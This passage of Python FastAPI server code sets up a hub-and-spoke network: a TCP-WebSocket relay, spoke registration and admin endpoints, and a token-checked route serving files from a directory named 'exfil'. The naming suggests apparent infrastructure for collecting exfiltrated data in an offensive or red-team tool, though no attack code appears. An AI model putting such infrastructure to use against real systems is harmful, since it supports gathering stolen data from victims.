            d_done.set()

    async def ws_to_tcp():
        try:
            while True:
                msg = await ws.receive()
                if "text" in msg and msg["text"]:
                    d_writer.write((msg["text"] + "\n").encode())
                    await d_writer.drain()
        except (WebSocketDisconnect, asyncio.CancelledError, Exception):
            pass

    t_tcp = asyncio.create_task(tcp_to_ws())
    t_ws = asyncio.create_task(ws_to_tcp())

    done, pending = await asyncio.wait([t_tcp, t_ws], return_when=asyncio.FIRST_COMPLETED)
    for t in pending:
        t.cancel()
        try:
            await t
        except asyncio.CancelledError:
            pass

    try:
        await ws.close()
    except Exception:
        pass


# ── Hub: incoming spoke WebSocket ─────────────────────────────────────────────

@app.websocket("/ws/spoke")
async def ws_spoke(ws: WebSocket, spoke_id: str = "", secret: str = ""):
    if _st.IS_SPOKE:
        await ws.close(code=4003, reason="this node is a spoke, not a hub")
        return
    if not spoke_id:
        await ws.close(code=4002, reason="missing spoke_id")
        return
    from .spoke_hub import handle_spoke_connection
    await handle_spoke_connection(ws, spoke_id, secret)


# ── Spoke-mode: expose spoke file-download endpoint ───────────────────────────

@app.get("/api/exfil/spoke-file/{rel_path:path}")
async def spoke_serve_file(rel_path: str, token: str = "", request: Request = None):
    if not _st.IS_SPOKE:
        from fastapi.responses import JSONResponse
        return JSONResponse({"error": "not a spoke"}, status_code=404)
    import hmac as _hmac, hashlib as _hashlib
    expected = _hmac.new(
        _st.SPOKE_SECRET.encode(),
        f"{_st.SPOKE_ID}:{rel_path}".encode(),
        _hashlib.sha256,
    ).hexdigest()
    if not _st.SPOKE_SECRET or not _hmac.compare_digest(token, expected):
        from fastapi.responses import JSONResponse
        return JSONResponse({"error": "forbidden"}, status_code=403)
    from .state import get_exfil_dir
    edir = get_exfil_dir()
    path = (edir / rel_path).resolve()
    if not path.is_relative_to(edir.resolve()) or not path.is_file():
        from fastapi.responses import JSONResponse
        return JSONResponse({"error": "not found"}, status_code=404)
    return FileResponse(str(path))


# ── Hub: spokes status API ────────────────────────────────────────────────────

@app.get("/api/spokes")
async def list_spokes(request: Request):
    if not _state.is_admin(request):
        from fastapi.responses import JSONResponse
        return JSONResponse({"error": "forbidden"}, status_code=403)
    from .spoke_hub import connected_spokes, drained_spokes, spoke_info
    from . import database as _db
    db_spokes = await _db.get_spokes()
    live_ids = set(connected_spokes.keys())
    for s in db_spokes:
        s["online"]  = s["id"] in live_ids
        s["drained"] = s["id"] in drained_spokes
        live = spoke_info.get(s["id"], {})
        for field in ("cpu_pct", "mem_pct", "uptime_s", "version"):
            s[field] = live.get(field)
    return db_spokes


@app.post("/api/spokes/register")
async def spoke_register(request: Request):
    from fastapi.responses import JSONResponse
    if not _state.is_admin(request):
        return JSONResponse({"error": "forbidden"}, status_code=403)
    body = await request_json(request)
    public_url = (body.get("public_url") or "").strip()
    label      = (body.get("label") or "").strip()
    if not public_url:
        return JSONResponse({"error": "public_url required"}, status_code=400)

    import secrets as _sec
    spoke_id = "spoke-" + _sec.token_hex(4)
    secret = _state.SPOKE_SECRET or ""

    domain = await _state.get_server_domain()
    hub_ws = f"wss://{domain}/ws/spoke" if domain else "wss://<HUB_DOMAIN>/ws/spoke"

    config = "\n".join([
        f"GREVIKT_ROLE=spoke",
        f"SPOKE_ID={spoke_id}",
        f"SPOKE_SECRET={secret}",
        f"SPOKE_HUB_URL={hub_ws}",
        f"SPOKE_PUBLIC_URL={public_url}",
    ])

    from . import database as _db
    await _db.upsert_spoke(spoke_id, status="pending", public_url=public_url or None)

    return {
        "spoke_id":       spoke_id,
        "secret_token":   secret,
        "config_template": config,
        "label":          label,
    }


@app.post("/api/spokes/{spoke_id}/disconnect")
async def spoke_disconnect(spoke_id: str, request: Request):
    from fastapi.responses import JSONResponse
    if not _state.is_admin(request):
        return JSONResponse({"error": "forbidden"}, status_code=403)
    from .spoke_hub import disconnect_spoke
    ok = await disconnect_spoke(spoke_id)
    return {"ok": ok, "spoke_id": spoke_id}


@app.post("/api/spokes/{spoke_id}/drain")
async def spoke_drain(spoke_id: str, request: Request):
    from fastapi.responses import JSONResponse
    if not _state.is_admin(request):
        return JSONResponse({"error": "forbidden"}, status_code=403)
    body = await request_json(request)
    drain = bool(body.get("drain", True))
    from .spoke_hub import set_drain, is_drained
    set_drain(spoke_id, drain)
    return {"ok": True, "spoke_id": spoke_id, "drained": is_drained(spoke_id)}
